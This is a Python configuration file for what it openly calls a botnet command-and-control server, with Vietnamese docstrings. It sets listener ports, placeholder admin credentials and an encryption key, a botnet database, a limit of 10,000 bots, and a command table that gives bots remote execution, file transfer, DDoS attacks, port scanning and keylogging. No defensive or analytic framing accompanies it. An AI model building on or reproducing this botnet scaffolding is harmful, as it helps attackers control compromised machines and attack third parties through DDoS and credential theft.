#!/usr/bin/env python3
"""
Server Configuration
Cấu hình cho Command & Control Server
"""

import os
import json
from pathlib import Path
from typing import Dict, Any

class ServerConfig:
    """Cấu hình server C&C"""
    
    # Server settings
    HOST = "0.0.0.0"
    PORT = 4444
    WEB_PORT = 8080
    SSL = False
    SSL_CERT = None
    SSL_KEY = None
    
    # Authentication
    ADMIN_USERNAME = "admin"
    ADMIN_PASSWORD = "changeme123"
    API_KEY = "your_api_key_here"
    
    # Encryption
    ENCRYPTION_KEY = b"your_32_byte_encryption_key_here_1234"
    
    # Database
    DB_PATH = Path("data/botnet.db")
    
    # Logging
    LOG_LEVEL = "INFO"
    LOG_FILE = Path("logs/server.log")
    
    # Bot settings
    HEARTBEAT_INTERVAL = 60  # seconds
    MAX_BOTS = 10000
    BOT_TIMEOUT = 300  # seconds
    
    # Commands
    COMMANDS = {
        "ping": "Ping bot",
        "info": "Get bot info",
        "exec": "Execute command",
        "download": "Download file",
        "upload": "Upload file",
        "ddos": "Start DDoS attack",
        "stop": "Stop attack",
        "scan": "Start port scan",
        "keylog": "Start keylogger",
        "update": "Update bot",
        "kill": "Kill bot",
        "sleep": "Sleep bot"
    }
    
    @classmethod
    def load(cls, config_file: str = None):
        """Load configuration from file"""
        if config_file and Path(config_file).exists():
            with open(config_file, 'r') as f:
                config = json.load(f)
                for key, value in config.items():
                    if hasattr(cls, key):
                        setattr(cls, key, value)
    
    @classmethod
    def save(cls, config_file: str = "config.json"):
        """Save configuration to file"""
        config = {
            key: value for key, value in cls.__dict__.items()
            if not key.startswith("_") and not callable(value)
        }
        with open(config_file, 'w') as f:
            json.dump(config, f, indent=4)
    
    @classmethod
    def get_db_path(cls) -> Path:
        """Get database path"""
        cls.DB_PATH.parent.mkdir(parents=True, exist_ok=True)
        return cls.DB_PATH